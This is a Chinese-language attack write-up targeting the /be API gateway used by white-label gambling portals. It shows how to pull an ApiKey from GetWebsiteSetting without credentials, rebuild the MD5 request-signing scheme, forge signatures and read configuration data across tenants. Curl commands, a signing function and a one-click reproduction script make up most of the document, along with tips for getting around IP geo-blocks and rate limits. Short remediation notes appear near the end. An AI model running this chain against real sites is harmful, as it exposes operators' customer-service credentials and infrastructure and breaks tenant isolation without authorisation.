# 白标博彩门户 /be 微服务网关：匿名配置下发 → ApiKey 泄漏 → 签名伪造 → 全量 no-login 接口未授权读取（含跨租户枚举）

## 0. 适用面与前置条件

- 目标形态：门户前端（Vite/Vue SPA）+ 后端以 `/be/<service>/v1|v2/<Controller>/<Action>` 形式暴露的 POST-only 微服务网关，响应头常见 `Server: gocache`。
- 无需任何账号 / Cookie / Authorization / 会话。
- 请求头必须齐：浏览器 UA、`Content-Type: application/json`、`DeviceType: 1`、`Language: zh-CN`。
- 出口 IP 需在目标放行区（部分门户对特定地区出口做门禁；SG/HK/JP 出口通常可通）。
- 本链只做**只读**调用：GetWebsiteSetting / GetSiteConfig 等 `no-login` 接口，不触发任何写操作。

## 1. 判入口：确认是真网关而不是 SPA 回落

```bash
curl.exe -sk --noproxy "*" --http1.1 \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36" \
  "https://<HOST>/be/global/api/v2/Site/GetSiteConfig"
```

判据：`405` + `Allow: POST`。

- 405/Allow 说明 `/be/*` 后面是真 API 网关（按方法路由），不是 SPA 的 index.html 回落（回退通常是 200 + text/html 的数 KB 外壳）。
- 若任何 `/be/*` 都回 200 HTML，说明该 host 不是这套网关，换域名/源站/端口。

入口清单从首页 bundle 提取（grep `"/be/`、`appauth`、`getNoLoginParams`、`getSignature`）。`no-login` 前缀的调用点即候选接口，常见业务面：站点配置、公告、轮播、币种、登录设置、账号规则、试玩登录、图码。

## 2. 零凭据拿租户标识 + API 签名密钥

```bash
curl.exe -sk --noproxy "*" --http1.1 -X POST \
  -H "Content-Type: application/json" \
  -H "DeviceType: 1" \
  -H "Language: zh-CN" \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36" \
  --data-binary '{"Domain":"https://<HOST>"}' \
  "https://<HOST>/be/appauth/v1/Domain/GetWebsiteSetting"
```

期望：`200` + JSON（本实例 700B 左右）：

```json
{"Error":[],"Code":200,"Result":{
  "WebsiteId":"<WebsiteId>",
  "MerchantId":"<MerchantId>",
  "ApiKey":"<REDACTED>",
  "WebSiteCode":"<WebSiteCode>",
  "TitleName":"<站点品牌名>",
  "...":"..."
}}
```

- `ApiKey` 就是前端 `getNoLoginParams/getSignature` 的验签密钥，零凭据直接下发。
- `WebsiteId` / `MerchantId` 是租户标识，后续每个业务请求都要带，且必须与 ApiKey 同租户。
- `Ip` 字段回显服务端看到的客户端 IP，可用于确认出口是否被正确识别。

## 3. 签名算法（从 bundle 逐字还原，已用已知正确 Sign 反推校验）

```text
Sign = md5( lower( 按 key 名升序，仅拼接 body 中除 Sign 以外各字段的 value，无分隔符 ) + ApiKey )
```

要点（错一个就不通过）：

1. **只拼 value**，不带 `key=`，字段之间无 `&`、无分隔符；
2. 顺序是**按 key 名升序**（`MerchantId` 在 `WebSiteId` 之前）；
3. 整个 value 串 `lower()` 转小写；
4. 末尾**原样**追加 `ApiKey`（大小写敏感，不转小写）；
5. `Sign` 自身不参与签名；若接口还需 timestamp/nonce，则一并参与（按 bundle 实现）。

参考实现：

```python
import hashlib

def make_sign(body: dict, api_key: str) -> str:
    items = sorted((k, v) for k, v in body.items() if k.lower() != "sign" and v is not None)
    raw = "".join(str(v) for _, v in items).lower() + api_key
    return hashlib.md5(raw.encode("utf-8")).hexdigest()

# 例：body = {"WebSiteId": "...", "MerchantId": "..."}
# raw = "<merchantid><websiteid>".lower() + ApiKey
```

## 4. 伪造签名调用 no-login 业务接口

```bash
curl.exe -sk --noproxy "*" --http1.1 -X POST \
  -H "Content-Type: application/json" -H "DeviceType: 1" -H "Language: zh-CN" \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36" \
  --data-binary '{"WebSiteId":"<WebsiteId>","MerchantId":"<MerchantId>","Sign":"<上一步算出的 32 位小写 md5>"}' \
  "https://<HOST>/be/global/api/v2/Site/GetSiteConfig"
```

期望：`200` + `application/json`（本实例 2390B），返回完整站点运行配置。可读字段类型（按目标不同）：

- `Resource.Cdn`：静态资源 CDN 域
- `Language`：站点启用的语言集合
- `CustomerService`：Live800/在线客服的 key / gid / sa、官方邮箱、代理登录域、移动备用域、影视站域
- `DefaultCurrency`：默认币种
- 其余：支付/通道开关、公告位、图码配置等

## 5. 判据（缺一不可）

1. 第 1 步 `405 + Allow: POST` —— 入口是真网关；
2. 第 2 步 `200` 且 `Code==200`，`Result` 内出现 `ApiKey` 且长度为 32/64 的密钥形态 —— 验签材料泄漏；
3. 第 4 步 `200` 且响应体是业务 JSON（长度显著大于网关错误体），不是错误码 —— 签名伪造成功；
4. **阴性/正向对照（关键）**：把 `WebSiteId`/`MerchantId` 换成前端里的全局默认值或随机值，其余不变 → 回业务错误码（非 200 业务数据）。说明网关**不是无脑放行**，而是「签名正确 + 租户标识正确」才出数据，泄漏的 ApiKey 正是唯一缺失的签名材料。

只看到第 2 步只能定级为「敏感信息泄露」；走通第 3、4 步才是「签名保护对匿名者失效」。

## 6. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 400/参数错误 | 缺 `Content-Type: application/json` / `DeviceType: 1` / `Language: zh-CN` |
| 401/签名错误 | 拼串带了 `k=` 或分隔符；未转小写；把 ApiKey 也 lower 了；把 `Sign` 自身拼进去；字段顺序非 key 升序 |
| 签名正确但仍业务错误 | `WebsiteId`/`MerchantId` 与 ApiKey 不属同一租户（常见于照抄前端全局默认值） |
| 405 且不是 `Allow: POST` | 路径不在该网关；或命中了另一层反代 |
| 403 / 连接重置 / TLS 超时 | 出口 IP 被门禁；换出口，或用 `--resolve` 钉真实 A 记录绕开本机 fake-IP/DNS |
| 200 但 text/html 数 KB | SPA 回落，不是真接口；确认 `/be/` 前缀与 host |
| 签名过期/时间戳错 | 该接口的 body 还需 `Timestamp`/`Nonce`，检查 bundle 里 getNoLoginParams 的附加字段并一并参与签名 |

## 7. 一键复现脚本

```python
#!/usr/bin/env python3
"""白标博彩门户 /be 网关：GetWebsiteSetting 取 ApiKey → 伪造 Sign → 读 no-login 接口"""
import hashlib, json, ssl, sys, urllib.request

HOST = sys.argv[1] if len(sys.argv) > 1 else "https://<HOST>"
CTX = ssl.create_default_context(); CTX.check_hostname = False; CTX.verify_mode = ssl.CERT_NONE
HDR = {
    "Content-Type": "application/json",
    "DeviceType": "1",
    "Language": "zh-CN",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
}

def post(path, body):
    req = urllib.request.Request(HOST.rstrip("/") + path,
                                 data=json.dumps(body).encode(), headers=HDR, method="POST")
    with urllib.request.urlopen(req, timeout=20, context=CTX) as r:
        raw = r.read()
    return r.status, len(raw), json.loads(raw.decode("utf-8", "replace"))

def make_sign(body, api_key):
    raw = "".join(str(v) for _, v in sorted((k, v) for k, v in body.items()
                                            if k.lower() != "sign")).lower() + api_key
    return hashlib.md5(raw.encode()).hexdigest()

st, n, j = post("/be/appauth/v1/Domain/GetWebsiteSetting", {"Domain": HOST})
res = j.get("Result") or {}
print("[1]", st, n, "WebsiteId=", res.get("WebsiteId"), "MerchantId=", res.get("MerchantId"),
      "ApiKey=", "LEAKED" if res.get("ApiKey") else "NONE")

body = {"WebSiteId": res.get("WebsiteId"), "MerchantId": res.get("MerchantId")}
body["Sign"] = make_sign(body, res["ApiKey"])
st, n, j = post("/be/global/api/v2/Site/GetSiteConfig", body)
print("[2]", st, n, json.dumps(j, ensure_ascii=False)[:600])
```

## 8. 影响与后续

- 网关的「签名防刷」对匿名者完全失效：任何人都能合法调用全部 `no-login` 接口。
- 单条 `GetSiteConfig` 即可暴露运营方的 CDN、客服系统凭据三元组、官方邮箱、代理登录域、移动备用域、备用影视站等外围基础设施，为横向（撞客服后台、撞代理后台、找同运营方其他门户）提供直接入口。
- 修复方向：`GetWebsiteSetting` 不下发 ApiKey（改为下发改签名后的公钥/一次性 token）；`no-login` 接口的签名密钥按会话/时间签发；对域名参数做归属校验。

## 9. 跨租户扩展：`Domain` 参数是全局租户注册表（findings 1082 + 1086 补齐）

前提：同一网关承载同运营方多个品牌租户（各自 host）。无需目标租户的任何凭据，也无需能访问该租户站点。

### 9.1 换 Domain 枚举其他租户的验签材料

```bash
# 仍打同一个网关 host，只把 Domain 换成同运营方的另一个品牌域
curl.exe -sk --noproxy "*" --http1.1 -X POST \
  -H "Content-Type: application/json" -H "DeviceType: 1" -H "Language: zh-CN" \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36" \
  --data-binary '{"Domain":"https://<OTHER_TENANT_HOST>"}' \
  "https://<GATEWAY_HOST>/be/appauth/v1/Domain/GetWebsiteSetting"
```

判据：

1. `200 / Code=200`，且 `Result` 里的 `WebsiteId / MerchantId / ApiKey / WebSiteCode` 与本站不同 → `Domain` 是**全局租户注册表查询**，不是按请求 Host 绑定。
2. **负控**：`Domain` 填一个未注册域名 → `200 / Code=400「伺服器繁忙，請稍後再試」`（不是兜底到默认租户）。说明确为真实查表，枚举有效但只覆盖已注册租户。
3. 前端 bundle 里常硬编码一个默认租户（`WebSiteId=<默认>` / `MerchantId=<默认>`），可直接作为第二个样本。

### 9.2 用别人的钥匙在「本网关」签名（验签与租户 host 解耦）

```bash
# 三元组全部换成 9.1 拿到的另一租户；URL 仍是本网关 host
curl.exe -sk --noproxy "*" --http1.1 -X POST \
  -H "Content-Type: application/json" -H "DeviceType: 1" -H "Language: zh-CN" \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36" \
  --data-binary '{"MerchantId":"<OTHER_MerchantId>","WebSiteId":"<OTHER_WebsiteId>","Sign":"<用 OTHER 租户 ApiKey 算出的 md5>"}' \
  "https://<GATEWAY_HOST>/be/global/api/v2/Site/GetSiteConfig"
```

`200` + 业务 JSON（本实例 2374B，含 CDN、多语言、客服配置三元组）⇒ 验签网关只校验「Sign 与 body 三元组自洽」，不与请求 Host / SNI 所属租户比对。**拿到任一租户的钥匙，就能在该网关的任意 host 上替该租户签名。**

### 9.3 边界与常见失败

| 现象 | 含义 |
|---|---|
| 换 Domain 回 `Code=400「伺服器繁忙」` | 该域未在该网关租户注册表内；不代表接口失效，换同运营方品牌域再试 |
| 品牌域直连 SG/HK 出口 `403 / 1182`（边缘封站） | 只封站点访问，**不影响**网关上的租户枚举与签名读取 |
| 换租户后签名回业务错误 | 三元组与 ApiKey 未同租户，或该接口另有 Timestamp/Nonce |
| 连续请求被限频/连接重置 | 枚举保持 ≥3s/发、并发 1；出口 IP 被门禁时换 SG/HK/JP |
| 目标 host 本身不在注册表 | 该网关不服务它，本链不适用 |

### 9.4 影响升级

从「本站配置泄漏」升级为**租户隔离失效**：一次匿名调用即可枚举同运营方全部已注册租户的验签材料，逐个签名读取各自的 no-login 面（站点配置、客服凭据、代理后台域、移动/影视备用域等），并可继续用各自 ApiKey 打 appauth 的 User/Member 族接口试探登录设置与试玩面。

### 9.5 补充修复建议

1. `Domain/GetWebsiteSetting` 只在 Domain 属于**请求 Host 所属租户**时才返回，且不下发 ApiKey；
2. 验签层把 `WebsiteId/MerchantId` 与请求 Host/SNI 强绑定，禁止 A 租户 key 在 B 租户 host 上验签；
3. 密钥服务端持有，前端改用短期一次性 nonce/token；
4. 对 `Domain` 参数做归属校验、注册表查询审计与限流。